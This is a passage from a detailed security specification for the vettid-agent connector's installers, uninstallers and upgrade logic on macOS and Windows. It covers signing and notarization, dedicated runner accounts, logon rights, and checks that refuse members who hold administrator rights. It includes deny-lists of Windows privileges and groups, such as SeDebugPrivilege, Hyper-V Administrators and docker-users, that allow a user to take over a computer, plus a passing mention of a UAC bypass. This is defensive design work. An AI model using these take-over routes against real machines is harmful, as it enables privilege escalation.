System keychain uses access lists, not access groups, so `keychain-access-groups` is not involved. If any step fails, the protector question (AGENT-SEPARATE-ACCOUNT Q4) goes back to the owner before parts 2 and 3. **A key-handling change, said plainly** (a security path, §9 rule 6): with root creating the item at `pair`, the elevated command generates the data key and writes it, where today the connector does (§4.2, a new data key at each pairing). Any later rotation of the data key also goes through an elevated command. It gets its own independent review before code. **2. Signing**: every Mach-O signed with the Developer ID Application certificate (Apple Development in testing), the hardened runtime and a timestamp. The connector is the bundle's `CFBundleExecutable` in `vettid-agent.app`, the only Mach-O that gets the embedded provisioning profile, and so the only one with a restricted entitlement (`keychain-access-groups`, for the same-account mode, §4.2). The stub is a separate executable in the bundle's `Contents/Helpers/` with no restricted entitlement. The run helper is a bare executable with no entitlements, in `/Library/PrivilegedHelperTools/` (not `/usr/local/libexec`, which Homebrew may give to the user). The run helper is never given Full Disk Access: macOS holds the responsible process accountable, so that grant would cover every run. **3. A signed, notarized installer package** (`vettid-agent-<version>.pkg`), signed with the owner's **Developer ID Installer** certificate, notarized (which covers every Mach-O inside) and stapled. Like A5.3, it is not reproducible across machines, vouched for by the Developer ID and the release key (AG4). Its payload is root:wheel, with nothing group- or world-writable (`pkgbuild --ownership recommended`, checked). It places only the shared parts: the app in `/Library/Application Support/VettID/agent/`, the helper and its launchd job (root:wheel 0644, with `AssociatedBundleIdentifiers` so it shows under VettID in Login Items), and the uninstaller. `postinstall` runs as root and only loads the helper's job; on an upgrade it reloads that job (`bootout`, then `bootstrap`) and restarts the pairings' daemons, whose state stays. Any Mach-O in the package's scripts is signed too. Plists rather than `SMAppService.daemon`, because the per-pairing plists can't live inside the signed bundle. **Per pairing, `vettid-agent install` (as root) does the rest**: the connector user `_vettid<n>` and the runner users `_vettidrun<n>a` and `b` (`dscl`: uids below 500 with a collision check, `Password '*'`, `PrimaryGroupID`, `RealName`, `IsHidden`, shell `/usr/bin/false`, home `/var/empty`; not `sysadminctl`, whose secure-token and home-folder side effects are unwanted); the member-only group for the socket; `<n>/` and its run root, created fresh with `mkdir` (anything already there is refused, never reused); the daemon's and socket's plists (root:wheel 0644, `launchctl bootstrap system`), with `AssociatedBundleIdentifiers`, and `status` reports when the member has switched them off. The socket's parent is a persistent root-owned folder, `/Library/Application Support/VettID/agent/run/` (0755), since launchd's `Sockets` doesn't create parents and `/var/run` is cleared at boot. A test checks that the member's stub reaches the socket right after `install` adds the member to the group, without logging out. **The uninstaller** runs as root. It `bootout`s every job, ends their processes, and deletes the users and the group and the System keychain items. It removes the state and the run root without following links (`fts` with `FTS_PHYSICAL`, or `O_NOFOLLOW` and `fstat` at each step): those trees belong to `_vettid<n>` and the runners, and a planted symbolic or hard link must not make root remove or change anything outside them. It does not overwrite files (on APFS and an SSD that achieves nothing, and the keys are in the keychain). Then it runs `pkgutil --forget`. A pairing still live is unlinked first, or the uninstaller says plainly that it was not, and that the phone still lists it. `scripts/sign-release` gains the package, in this order: sign each Mach-O and the app, notarize the app and staple it; then build the `.pkg` around the stapled app, sign it, notarize it and staple it; then add the package to `SHA256SUMS` and its release-key signature. Stapling the app after the package is built would leave the copy inside unstapled. Note: member folders under `~/Documents` or `~/Desktop` (Q1 a) are protected by macOS privacy controls (TCC), so a runner started by the daemon is refused there unless access is granted; this is a limit of macOS runs, recorded for A3.8 on macOS. | The keychain check passes, or its failure is reported to the owner. For each Mach-O: `codesign --verify --strict`, and `codesign -dvv` showing the signing chain, `flags=runtime` and a timestamp. `codesign -d --entitlements -` shows, for the connector, the entitlements its profile authorizes and no others, and none restricted for the stub and the helper. For the package: `pkgutil --check-signature`, a payload with nothing group- or world-writable, and `spctl --assess --type install -vv` reporting `source=Notarized Developer ID`. `stapler validate` for the `.pkg`, and for the app as installed from it (bare executables can't be stapled). `spctl --assess --type execute -vv` on the installed app reports `source=Notarized Developer ID`. The package installs, `install` and the uninstaller run, a planted link in the state tree is not followed, and nothing is left behind, on a Mac other than the build Mac (checked and listed in the README). A dry run of `sign-release` on a test tag produces all of it. |
| A5.5 | **Windows installer and uninstaller for the separate-account mode** (0.1.16, AG14; card #15759; note §3, §5; moved forward from A5; after A3.10c). `vettid-agent install --name <n> --member <user>` as an administrator: the member named explicitly and confirmed (under UAC the person who ran it is the administrator), names unique on the computer (a second install of a name is refused), the two runner users (`vtdr-<8 hex>-1` and `-2`; the hash and collision rule of A3.10a (8)) and their rights (0.1.26, the owner's a on GC #22326: `SeBatchLogonRight` granted and the effective right checked (the lead's call), no explicit `SeInteractiveLogonRight`, before 0.1.26 granted, console logon denied (`SeDenyInteractiveLogonRight`, the owner's a on GC #22440), RDP and network logon denied, the three denies re-checked by the elevated `status` and at install and upgrade only (the service cannot read the rights), password never expires, a random password that meets the local complexity policy (`install` checks it), hidden from the sign-in screen; A3.10c), the service (vettid/vettid-agent#53) as `NT SERVICE\vettid-agent-<n>` with (0.1.26, the owner's a on GC #22341) `SeAssignPrimaryTokenPrivilege` granted to the service SID through LSA, that one only, the required-privileges list set to exactly `SeChangeNotifyPrivilege` and `SeAssignPrimaryTokenPrivilege` (`SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO`), and `SidType` unrestricted (A3.10b), with a quoted `ImagePath` under `Program Files` (every folder up the path checked as the `--run-path` rule does), the configuration file, the pipe's name. `pair` and `forget` run elevated, from the administrator-only path, through the Start menu's elevated shortcut ((0.1.32) until the shortcut is built, the equivalent the install's text gives and the owner approved, GC #27519: the program by the administrator-only absolute path the install prints, from a prompt opened with "Run as administrator"; the README gives both) (`share` is not built: it is card #15814, A5.5a, and until then runs use `work/` only); the README gives that and says to start them only so, and says plainly that UAC set to "never notify" gives no protection from this. The installer grants the member `SERVICE_START` and `SERVICE_QUERY_STATUS` on that service only, never `SERVICE_CHANGE_CONFIG` or `SERVICE_STOP`, so the agent cannot repoint or reconfigure it (the lead's call). (0.1.25, the lead's ruling, GC #21838) Connector services must not be hidden from each other: each `vettid-agent-*` service is created through the service manager, so it has its key under the registry's service keys, which any account may list (measured for a standard user, an administrator and the connector's virtual service account, the last in a real service by vettid-agent's `TestSelfCheckService`). The uninstaller stops and removes the service, the runner accounts and their processes, the runners' logon-right entries (0.1.26: the batch right and the console, RDP and network denies), (0.1.26) the service SID's LSA grant of `SeAssignPrimaryTokenPrivilege`, removed before the service is deleted, and the state folder after overwriting the state file (0.1.35: the state is deleted by the service's forget, and overwritten only with `--keys-overwrite`, below). (0.1.35, as vettid/vettid-agent#113 built; the lead's call c, GC #27920) First the service is checked to be install's (its command line and account); then, in order: the service forgets the pairing (it zeroes and removes its keys and state, which only its account can open); the service's start is disabled and it is stopped; the run accounts' processes are ended; the state folder, looked up again and checked on its handle (a folder, not a link, owned by the service SID); each run account the record vouches for, by its SID, then its rights and deny entries by that SID (0.1.56; before, the deny entries came first); the service account's grant, the service, its event source; the agent-folder entry, the configuration and the program folder; the profile. Uninstall overwrites the state folder's files (zeroed and flushed, then removed) only when the service's forget did not delete the keys and `--keys-overwrite` was given; without the flag such a run stops before anything is removed and says why. A run that stops can be run again and resumes (a disabled service is re-enabled for its forget; a state folder that can't be removed, or a service that can't be deleted, keeps the service and what a later forget needs; with no service, a refused state folder is named as left and the rest goes on). Every run that gets past its confirmation tells the member that the vault still lists the agent until they remove it in the app. The virtual account's profile stays "in use" for over a minute after the service is deleted (measured), so the uninstaller retries that removal later or says that it is left (0.1.35: whether it goes is not measured). (0.1.35, measured on windows-2025 CI) More than 10 minutes, with the profile's hive still loaded and its holder not identified; whether a restart frees it is not measured. The uninstaller retries for 2 minutes, then names it as left, says that running uninstall again after a restart tries again, and exits 1. The installer does not change `seclogon`, which runs no longer use (0.1.26; before, it warned when it found `seclogon` Disabled or not startable by the service's account). An upgrade is `vettid-agent install --upgrade --name <n>`, run by an administrator (a second plain install of a name is refused: install's preflight refuses a name whose program folder exists); it replaces the program files, the state staying, and it is what the "Versions differ" text of §11 points to. **The order** (as built, vettid/vettid-agent#114; the lead's calls a1, b1, c and d, GC #27976), under the install lock, with nothing changed if a check fails: (1) **Preflight** (as built, vettid/vettid-agent#114): the service is the one install makes, its configuration reads and its member passes the member checks again, the program folder and every folder above it are administrator-only and not links, both run accounts exist, are as specified and have the SIDs install recorded (0.1.56: a record that is missing, can't be read or lists only one account refuses the upgrade, and a repair (before its member check, which makes a service of its own), before its first change, with nothing migrated; before 0.1.56 a missing record was written at the end of the preflight), and the new program and launcher are there (the launcher must come with the program whenever one is installed, and the program is not the installed one). **The source folder** must be one only an administrator can change, and both files are read through handles that refuse a link (as built, vettid/vettid-agent#114). (2) **The hold**: the file `upgrading` in the pairing's program folder is written before any service, program or password change, owned by Administrators with a protected list: full control for Administrators and SYSTEM, read and execute for Users, so only an administrator can change it (not the SID record's list, which is Administrators and SYSTEM only); one that an earlier attempt kept is inherited, checked as the SID record is (as built, vettid/vettid-agent#114). (3) **Stop and sweep**: the service's start is disabled, the service stopped and confirmed stopped, and the run accounts' processes ended (as built, vettid/vettid-agent#114). (4) **The swap**: each file is written as `<file>.new`, the old one renamed to `<file>.old`, the new one renamed in; leftovers of an earlier attempt are settled first, and an `.old` still in use is moved aside under a fresh name and removed at the next restart (as built, vettid/vettid-agent#114). (5) **Read-back**: each placed file is read back and compared, and the program folder's access lists are checked again (as built, vettid/vettid-agent#114). (6) **First start**: the start type is set back to on demand and the new program started as the service; once it runs, the `.old` files are dropped (not before) (as built, vettid/vettid-agent#114). (7) **A new pair** (0.1.36, the lead's call a1: on every upgrade, whether or not a pair is stored; it replaces 0.1.32's rule that an upgrade sets a new pair only on an install whose runs are held because no pair is stored): each run account gets a new password bound to its SID, signs on as a batch job with it, and has its scheduled-task entries walked again with that logon's token (as built, vettid/vettid-agent#114). (8) **The hand-over**: the pair goes to the running service in a `runners` request with `tasks_restored`, and the service is stopped; the pair takes effect at its next start (as built, vettid/vettid-agent#114). (9) **The hold is removed** only after steps (1) to (8) passed (as built, vettid/vettid-agent#114); a failed final stop of the service is only a note, and the hold is still removed (the running service started under the hold, so its slots are out of use until its next start, when the new pair takes effect). **The outcomes and what each leaves** (as built, vettid/vettid-agent#114; the texts are in §11): a failure at (1) to (3), or at (4) to (6) with the old files put back, is `ErrUpgradeStopped` and the program is as it was; cleanup sets the start back: disabled if it was found disabled, otherwise on demand (only whether it was disabled is recorded, so a start found automatic comes back on demand), and the hold is removed only if this attempt wrote it. Setting it back to on demand can itself fail, which leaves it disabled and joins that error on stderr (on these paths the start is still disabled, so only that direction arises). If removing a hold this attempt wrote fails, the error joins `ErrUpgradeRunsHeld` and runs stay held, but the command prints the Stopped (or NoStart) text, so only stderr says so: read stderr to see whether runs stay held; a text that says so is owed (7b ix). A new program that does not start is `ErrUpgradeNoStart`, with the old files put back, the start as found (the same two failures apply), and the hold removed if this attempt wrote it. `ErrUpgradeHalf` has three causes: the put-back of the old files fails; the new program cannot be confirmed stopped; or it is confirmed stopped but the start cannot be disabled again to put the files back. The hold stays in every case, and the new files may be in place. The start is left disabled, except where disabling it again failed (the second and third causes): then it may be on demand; for the third cause the error says so, and for the second only the disable call's own error is joined. The `.old` files are named only for a failed put-back. A failure at (7) or (8) (a password, the batch logon, the deny entries, a refused or failed hand-over, or the service keeping its hold) is `ErrUpgradeRunsHeld`: the new program is in place, the hold stays, the start is as found (on demand, or disabled again if this attempt found it disabled; that disable can itself fail, leaving it on demand, with the error on stderr), and the run accounts may have a new password the service does not hold. A lost or uncertain answer to the hand-over is `ErrUpgradeUnknown`, with the hold kept and the start as found: the service stores one generation, and a successful write replaces the old pair, so a query for whether a pair is stored can't tell the old pair from the new, and after a lost answer it is not known which pair is durable. A hold that cannot be removed after a pass is `ErrUpgradeRunsHeld`. **The inherited hold:** a later attempt removes only a hold it wrote itself when it stops, and restores the start state it found; it removes an inherited hold only when it finishes every step. **The service's side** (as built, vettid/vettid-agent#114; the lead's call b1): the service reads the hold at its start (no logon is tried, every slot is out of use with the reason) and at every run; a hold that is there or cannot be read is held. A `tasks_restored` request without a pair is refused. With a pair, the service stores it, then checks, by its own check (the one each run makes), both run accounts' entries on both top task folders, even when only the upgrade's hold file is there and none is kept in its store; it ends a hold kept in its store only if that passes (from its next start), and answers with exit status 5 and "Runs stay held" if not. It never takes the request's word that the entries are restored. The hold file itself is removed by the installer, not the service. **The SID record** (as built, vettid/vettid-agent#114; the lead's call c): `runners.sid` in the program folder, owned by Administrators with a protected list for Administrators and SYSTEM only, written (0.1.56) right after each run account is made, so that an install cut off part-way records every account it made, and written again without an account when install's undo has removed it and then its deny entries and rights by its SID (its line stays while any of them may be left, so that uninstall takes them off); with no account left the record is removed; it is read through a handle that refuses a link, an owner other than Administrators or SYSTEM, an allow entry that lets anyone else change it, an entry of another type, or no list; a run account whose name now has another SID is refused by upgrade, and left as it is by uninstall (0.1.56). **Uninstall** (0.1.54, vettid/vettid-agent#209) looks the run accounts' SIDs up once, at the start, checks them against the record and uses them for every later step; after the service is stopped it looks them up once more, only to compare: an account made, gone by its name or given another SID meanwhile, or a lookup that fails, stops it before anything more is removed. (0.1.56, the owner's b on GC #36358, with the lead's conditions GC #36357, #36360, #36369 and #36371.) Uninstall reads the record once (a file another program holds open is read again for about four seconds, then not trusted; upgrade and repair read it again the same way, and then stop before any change saying it is in use and to try again, not to uninstall and pair again) and removes only the run accounts it vouches for: an account under a run account's name that the record does not vouch for (no record, a record that can't be trusted (a link, a folder that can't be inspected, a file that can't be read), no line for its slot, or another SID) is left as it is, and so is the account a recorded SID names when it has another name now. Left as it is means: not deleted, not disabled, its processes not ended, and nothing with its SID taken off: its rights (`SeBatchLogonRight` and the three logon denies), its scheduled-task deny entries, its entries on shared folders and its name on the sign-in screen's hidden list all stay, because uninstall can't tell that it is the connector's; a deny entry or right is never removed from an account that stays. (Exceptions: shared-folder entries come off before the accounts' removal, so a run account renamed while uninstall runs, or one whose removal is then refused, may already have lost them; the rename's text says so.) An account left as it is keeps nothing else: the keys and state, the service, the configuration, the program and the record are removed as when no account is left; on each shared folder only the entries of the SIDs uninstall vouches for are taken off (an unknown slot is never guessed). The shared folders are listed before anything is removed, and shown at once (so that a stop or a crash doesn't lose them); when any account is left as it is, for whatever reason (no record, another SID than recorded, renamed before or during the run), every folder on that list is named once at the end as one where its entries may be left. "Held no entry for the run accounts" (status 1) is said only when both run accounts' SIDs were looked for. The record and the program folder stay only while a rerun can finish something by itself: a recorded SID that can't be looked up, a run account whose removal was refused, or rights or deny entries left on a deleted run account's SID. A shared folder that can't be reached keeps neither the keys nor the service: it is named with the SIDs. Named last, each with what an administrator does, are the record when it can't be trusted, the accounts left, and the shared folders whose entries can't all be attributed; the command exits with status 3 for any of them (with status 1 when something else is left too, or at a stop, which names the accounts found so far without saying it finished). **One rule for a run account of this install that is gone**, used by uninstall and by install's undo, and the place where they take its rights and deny entries off (`runner.Create`'s own cleanup of an account it could not finish takes its rights off after the delete without a lookup): the account is removed by its name while the name has the SID (or its name is found gone); then the SID is looked up. When it names no account, its rights and its scheduled-task deny entries are taken off by the SID, both tried whatever the remover did, and only when both succeed does it leave the record; when it names an account (renamed meanwhile), that account is left as it is and named, and nothing more is taken off; when the lookup fails, the SID stays in the record and that is said. So an account that stays keeps every right and deny entry. The remover itself takes no right off. A recorded SID that names no account at the start (the run account gone by its name) goes through the same rule, and its name comes off the hidden list unless another account has the name now (then a note says so). Install's deny step takes nothing off when it fails, and the entries a failed add made stay (`taskdeny.AddForKeeping`; upgrade and repair keep the add that takes them off again): the runner's undo takes them off, after the account. When the remover finds another account under the name (another SID took it after the second look), that account is left as it is and named, and the recorded SID goes through the rule; only that result decides what is kept. Texts of install's undo for an account the record never named (its write failed) say so, not that the record keeps its SID. When an account left by its name has another SID, or none, at uninstall's second look, the stop names it with both SIDs and gives no command. Install refuses while any account has a run account's name, and never takes an account over, so after an uninstall that left one the way back is to delete or rename it, then install and pair again; that chain is tested. Limits: a run account is disabled and deleted by its name, right after its SID is checked, so an administrator who swaps one in that instant is outside what uninstall can prevent; an install cut off between making an account and writing its line leaves an account no record vouches for, which a later uninstall leaves and names; an account no record vouches for that an administrator deletes as the text advises leaves its rights and deny entries on a SID that names no account (they give nobody anything, and nothing records them); a run account's name can stay on the hidden list after another account takes it (noted); a run account renamed, then deleted by hand later, leaves its rights and deny entries on its SID; on a folder where neither run account's SID is known, the member's own entry and `OWNER RIGHTS` stay with the others; a rename in the instant inside Windows' own by-name calls; a folder can be named twice (as left and among the folders where entries may be left); after a refused removal or a failed lookup, the folders are named only when found, at the start; names swapped between the two slots, and the read-only share's own detail, are not handled in 0.1.56. Uninstall (as built, vettid/vettid-agent#114) removes the hold only if nothing is left on entry to the program files' removal, and keeps and names it otherwise (the service may still start); a later profile cleanup can still leave something, and on the two early returns (the state folder can't be removed, or the service can't be deleted) the hold is kept but not named; it checks the folder above the program folder is not a link before a missing record counts as "no record" (0.1.56: a record that cannot be inspected is not trusted, and the uninstall goes on as above). **Part 7b** (the lead's call d, GC #27976; open Lows, not built): (i) leftover `.new`, `.old` and `.old-<hex>` files at uninstall; (ii) plain install's source check (the upgrade's source check already walks every ancestor); (iii) `dropOld` moving a file aside before scheduling its removal (and "removed at the next restart" is attempted: a failure to schedule it is ignored); (iv) starting the service before the hand-over; (v) a failed hold removal after a successful hand-over leaving the start on demand; (vi) a lockout from the old password; (vii) no real-Windows test of a persisted task hold; and, each owed (0.1.36): (viii) the Half text's "the connector's start is disabled" and "the files named" are not true on every Half path (see the outcomes); (ix) the Stopped and NoStart texts when removing the hold failed, which should say runs stay held and to read stderr; (x) notes such as "The install lock could not be released" are never printed on the Stopped, Half and NoStart outcomes (a silent failure); (xi) the install's Held text ("this release can't hand them over again") should name `install --upgrade` now. (The list is the reviews' remaining Lows, GC #28041.) The README says which tools a runner can use and how to install npm tools for runs in an administrator-only folder (GC #15751, #15763); a member's own tool installs, SSH agent and Git Credential Manager are not usable by a run. Unsigned build until Authenticode exists (A5.3). A3.8b and A3.9 start only after this row (owner edits #1002, #1003 applied 2026-11-21) | Windows tests (the note's §10 list): install and uninstall leave nothing behind (what is left, if anything, is listed in the README); a second install of a name is refused; a stub run by a user other than the member cannot use the pipe; `pair` run without elevation is refused; `pair` from a non-elevated member process speaking the protocol directly is refused by the service, and an elevated `pair` from an administrator account that is not the member works; an elevated `pair` against a squatted pipe is refused by the client; the member can start and query the service but cannot stop it, change its configuration or repoint its `ImagePath` (the rights above); a second Windows user's stub is refused; Defender and SmartScreen do not block the unsigned build, or the result is reported (0.1.17, fix round) The accounts have the hash names; a collision is refused; a reserved pairing name is refused; `%ProgramData%\VettID\agent` is created administrator-owned and not member-writable. (0.1.17, the lead's call, from the agent#52 blind pair) The installer refuses when UAC is off (`EnableLUA=0`) or when the member is the built-in Administrator (RID 500), and refuses when the member is in the Administrators group (owner decision a, GC #15862: the mode needs a standard member account), saying to make a standard account for daily use and the agent; the README says so (§11). **The service repeats the `EnableLUA` and RID 500 check whenever it judges a client elevated** (the lead's call, last round) and refuses `pair`, `forget` and `share` if either holds. **The service also refuses tools to an administrator member** (the lead's call): when the member's token holds the Administrators SID, enabled or deny-only, the admission gives no tools, and the stub answers every tool with `member_is_admin`; so a member added to Administrators after install is caught at their next sign-in (a token carries the groups from logon; until then it has no administrator rights). Other privileged groups (for example Backup Operators) are not checked by name; the README says the member should be a standard user in no such group. (0.1.31, as built in vettid/vettid-agent#106 and #107) **The member checks, in full:** (1) **A standard account** (0.1.51, owner's b, GC #27772; before it, a local account only, GC #27162 a): a local account is checked as below; a domain account by its own token ("A domain member", below); an Entra ID (work) account is refused before any sign-in (`ErrEntraID`), since a token built for it may lack the cloud groups and roles that make it an administrator. (chosen; not in the spec before) A domain controller, which has no accounts of its own, is refused (`ErrDomainController`); so is a computer whose product type can't be read, which gets the domain-controller text today. A name that is not a user account is refused (`ErrNotUser`). (2) **User Account Control in force:** `EnableLUA` the DWORD 0 is `ErrUACOff`; (chosen; not in the spec before) any other type or value but the DWORD 1 is a check not made. (chosen; not in the spec before) The installer's own token must be a full elevated one (`TokenElevationTypeFull`), so a setting turned on but not yet in force by a restart is refused (`ErrNotElevated`). The installer checks the token's type, not the caller's RID: it runs from an administrator account through a User Account Control prompt, and the built-in Administrator and SYSTEM, whose tokens are not split by default, are refused as installers (the built-in Administrator can be given Admin Approval Mode, and is then judged like any other). The service still admits them elevated for `pair` and `forget`, since the risk it guards against is the member's own programs, not the administrator's. (3) **Administrators read by SID:** besides the member's own groups (nested through global groups), the direct members of Administrators are read; the member itself is an administrator (`ErrAdministrator`); (chosen; not in the spec before) any well-known or built-in group (Everyone, Authenticated Users, INTERACTIVE, Local account and the like) and the computer's group of every account (RID 513) are each treated as making the member an administrator; (chosen; not in the spec before) a service account (SYSTEM, LOCAL SERVICE, NETWORK SERVICE, an `NT SERVICE\` account and the like) gets its own refusal (`ErrServiceInAdministrators`), naming the entry. The built-in Administrator is judged by SID (`S-1-5-21-…-500`), so a renamed one is refused too. (4) **Refused privileges** (chosen; not in the spec before): a member holding, through LSA, itself, its groups or the groups its token holds by how it signed in (Everyone, LOCAL, CONSOLE LOGON, INTERACTIVE, REMOTE INTERACTIVE LOGON, BATCH, NETWORK, Authenticated Users, This Organization, NTLM Authentication, Local account, Users, RID 513; (0.1.51) and the identity groups S-1-18-1 and S-1-18-3 to S-1-18-6; (0.1.52) and DIALUP, TERMINAL SERVER USER, This Organization Certificate, SChannel, Digest and Cloud Account Authentication, (0.1.53) and Microsoft Account Authentication, S-1-5-64-32; and, as a member of a local group, any Microsoft account's SID, S-1-11-…), or (0.1.51) a local group that holds one of those, any of `SeDebugPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege`, `SeLoadDriverPrivilege`, `SeTcbPrivilege`, `SeImpersonatePrivilege`, `SeCreateTokenPrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeManageVolumePrivilege` or `SeRelabelPrivilege` is refused (`ErrPrivileged`): each lets a program read, replace or act as another account's files and processes. (5) **The name is bound to the SID:** the member's SID is resolved to its name and back before the groups are read, and again after (the groups are read by name); a change refuses. (6) **Every check that can't be made refuses** (`ErrNotChecked`), with a text naming what could not be checked, never a secret (it can carry a SID, a registry value or a Windows error). (0.1.51, as vettid/vettid-agent#204 builds it) **A domain member** is checked in addition by a token that the domain builds for it without its password (`LsaLogonUser`, `KERB_S4U_LOGON`, a network logon). Windows makes that logon only for a domain account or SYSTEM, so the check runs as SYSTEM, for a moment, in a **check service** of its own: named `vettid-agent-member-check-` and a random suffix per run, started on demand, its access list SYSTEM and administrators only, running the installed program from its administrator-only folder, with the member's SID as its only input. It gives its verdict only after the installer, holding the check's process, tells it to by a service control that carries no data, so that the process can always be waited for. It answers only by its service-specific exit code, and "passed" is a value of its own that is not zero, so a crash, a stop, no answer or the time limit (2 minutes; chosen) is never a pass; the token never leaves it. (Each check, a pass included, leaves an event 7024 in the System log.) The member is refused when the token is another account's, holds no group or one that can't be read; when it holds Administrators in any state, deny-only included, or a group that is a direct member of Administrators; when it, or anything (4) names, holds a refused privilege; and when name and SID no longer match afterwards. **A token that can't be built refuses** (`ErrTokenNotBuilt`), naming Windows' reason; nothing falls back to the lookup by name. **When:** at the install, once the program is in its folder (a refusal undoes the install); at an upgrade, by the new program once it is in place (a refusal puts the old one back); at a repair, before anything changes. All three need the domain in reach. The service's own later checks don't build a token. **The check service's end:** its process is ended only in a settled state, and only once it is checked to run the connector's program; one that doesn't end is an error. A service whose process has ended and that is deleted, but that Windows still lists because another program holds it open, is a note, not a refusal. The check also has a time limit of its own (100 seconds; chosen), after which it ends without a pass, so that it doesn't outlive an installer that died. A leftover is found by the name's prefix by the next check (at an install, an upgrade or a repair) and by uninstall, under the install lock, and removed only if its type, account, exact command line and program are the connector's; any other is left alone and named: a check then refuses, and uninstall goes on and lists it as left. (0.1.52, as vettid/vettid-agent#207 builds it) **Groups as strong as Administrators** (chosen; not in the spec before): members of **Hyper-V Administrators** and of **docker-users** can take over the computer without being administrators and without a refused privilege, so each refuses as Administrators does (`ErrTakeOverGroup`), for every member, local or domain: the member itself, one of its groups or its token's groups in any state, and a group every account is in, or every one that signs in or runs in a certain way (SERVICE, BATCH and ALL SERVICES are such groups). A service's own account in one is not the member's way in and is not refused for it. Hyper-V Administrators is known by its SID, S-1-5-32-578; where Windows names it but has no such group (Windows Home), only its list of members is skipped: the SID among the member's groups still refuses. docker-users is this computer's own group of that name, looked up on this computer only, so no domain is asked and a domain's group of the same name doesn't count; once found it counts, and a failure to read it refuses as a check not made. A renamed docker-users isn't recognized (Docker finds it by that name too). Every local group is looked up qualified, as one of the built-in groups or this computer's own, and taken only as an alias of theirs. **A refusal after the group is left:** the member's running session keeps the group until it signs out; the check doesn't see that, so the texts say to sign out and in again. **Before an upgrade of a domain member** (chosen; not in the spec before), the installer asks whether a domain controller of the member's domain answers (`DsGetDcName`, forced rediscovery), before it holds, disables or stops anything, so that an upgrade off the domain's network leaves the running program alone. It asks by the domain's DNS name only, in at most 30 seconds in all; only `ERROR_NO_SUCH_DOMAIN` (1355) within that time refuses. Any other answer, no answer or no DNS name goes on to the token check, which stays the judge. An install has nothing running to protect and a repair checks the token before it changes anything, so neither asks. One case asks at a repair too: Windows gives no name for the member's SID, and it is a domain's (off the domain's network that is what Windows answers, so the account is not taken as gone); without a domain controller the text says so, otherwise the check is one not made. **The reason** for a token that can't be built carries the logon's substatus when Windows gives one (disabled, expired, locked out, outside its logon hours); which text is shown follows the status alone. (0.1.53, as vettid/vettid-agent#208 builds it) **A Microsoft account's SID** (S-1-11-…; chosen; not in the spec before): a token holds it once its account signs in with a Microsoft account linked to it, and which account it belongs to can only be told by an email address, which the connector never reads. So any such SID refuses the member when it is in Administrators or in one of the two groups above, or when LSA gives it, or a local group it is in, a refused privilege. Only a local account that Windows says is linked to no Microsoft account is exempt: `NetUserGetInfo` level 24, asked by name, of which only that flag is read, and the name still gives the member's SID afterwards. A failed read or a domain member is not exempt. Such a SID is shown as the SID, never by its name. **Local account (S-1-5-113) and this computer's None (RID 513) for a domain member:** no domain account is in either, so for a member known to be a domain's (not this computer's, not Entra) they don't count in the installer's own check, in Administrators or in a take-over group; the token check counts Local account if the token holds it. **The order of the reasons:** the member itself in Administrators; Administrators holding a group many accounts are in (Windows can count such a group's members as in Administrators, so this comes before the member's own groups); for a local member, Administrators among its groups; Administrators holding a Microsoft account's SID; then the take-over groups; then the rights. In each of the last two, what is certain (the member itself, a group it is known to be in) comes before a Microsoft account's SID that may be its own. A domain member's own groups and rights are checked only later, by its token, so it can get the "may be" text first although it holds the right, or is in the group, for certain. A leftover check service is named once in an install, upgrade or repair. A check service that an earlier run already marked for deletion, and that Windows still lists, is not waited for again. **What it doesn't see:** groups that depend on how the account signs in (smart card policy, authentication mechanism assurance), and what the domain changes after the check. (0.1.58, the owner's approval, GC #40381; from the domain lab run of vettid/vettid-agent#206) It doesn't see three more. **Logon hours:** outside them Windows refuses the member's sign-in (1328) while install passes, so nobody gets more rights that way. **The clock:** a member computer 10 minutes fast installs (measured in the lab). **A service under a member's account:** only an administrator can set one up; a program it runs then holds `SeImpersonatePrivilege`, given through the group SERVICE, while it runs as that service (not in the member's own sign-in, which the check sees); the check can't see it, and install goes through; a residual, accepted here. **Shown on a real domain** (0.1.58; the run of 2027-01-01 with the kit of vettid/vettid-agent#206, one domain, Windows Server 2025, the connector at `dd3d0140`, 37 results): every case with a fixed expectation of who may have the connector came out as expected. Ordinary domain members install and leave nothing after the uninstall, among them one whose user principal name differs from its short name, one with a second UPN suffix, and one whose name is another's UPN prefix. Administrators (directly, through a group, nested, domain local, Domain Admins) and members with a refused right or group are refused. A disabled, expired or locked-out account, or one denied network sign-in, is refused with its own text. An unreachable controller refuses install and upgrade and leaves the installed program as it is. The check's decision agrees with real interactive and batch sign-ins for every account compared; a service sign-in differs only by `SeImpersonatePrivilege` through the group SERVICE (above). **Not shown:** Entra ID, several domains or a forest trust, a read-only controller, Windows 11, and a real person at the consent prompt (the run takes the same split token the prompt would give). **The service's elevation re-check, as built:** for `pair` and `forget` (and `share`, A5.5a), an elevated client is refused (`elevation_unproven` in the service's log; (chosen; not in the spec before) the client is told only `not_allowed`) when User Account Control is not in force, read as `EnableLUA` the DWORD 1 **and** (chosen; not in the spec before) Windows' running flag (`RtlQueryElevationFlags`), either unreadable counting as not in force, or when the pairing's member is the built-in Administrator (judged by the member's SID: the risk is the member's own programs passing as elevated); a SYSTEM or built-in Administrator client is otherwise judged as before. (GC #27222, settled by the owner, GC #27295, a) A client that is the member and whose token holds Administrators is refused `pair` (`member_is_admin`), as it is refused tools: a program of such a member can elevate without a prompt through a known User Account Control bypass. An elevated `forget` from it still works (A3.10b, GC #15862 a); vettid/vettid-agent#107 refuses it, and vettid/vettid-agent#110 allows it again. `status`, the live query and `runners` are unchanged. The service logs the refusal's class, a fixed word, never the error's text. Tests: each refusal, at install and at the service (UAC off, configured but not in force, RID 500, a member in Administrators at install and through a well-known group, a service account in Administrators, RID 513 in Administrators, a refused privilege through a group, (0.1.51) also through a sign-in group in a local group, a domain member by each of its token's refusals and with a token that can't be built, an Entra ID member, a domain controller, a member added to Administrators after install). (0.1.19, GC #15936; 0.1.26, GC #22341 and #22326) After install the service's required-privileges list is exactly `SeChangeNotifyPrivilege` and `SeAssignPrimaryTokenPrivilege`, and the service SID holds exactly one right through LSA, `SeAssignPrimaryTokenPrivilege`; `SidType` is unrestricted; the service starts and its token holds those two privileges only; an install that leaves the default list, or adds another grant, is caught by the service's self-check (it refuses to run and `status` says why), and (0.1.37) if an installed pairing later loses its grant, its next start fails with 1297 (the Windows Server 2025 test of vettid/vettid-agent#117 observed no event 7000 for that start), with `status`, answered by the stub from that start's error, naming the missing grant, and `install --repair` giving it back; the runners' effective rights read back 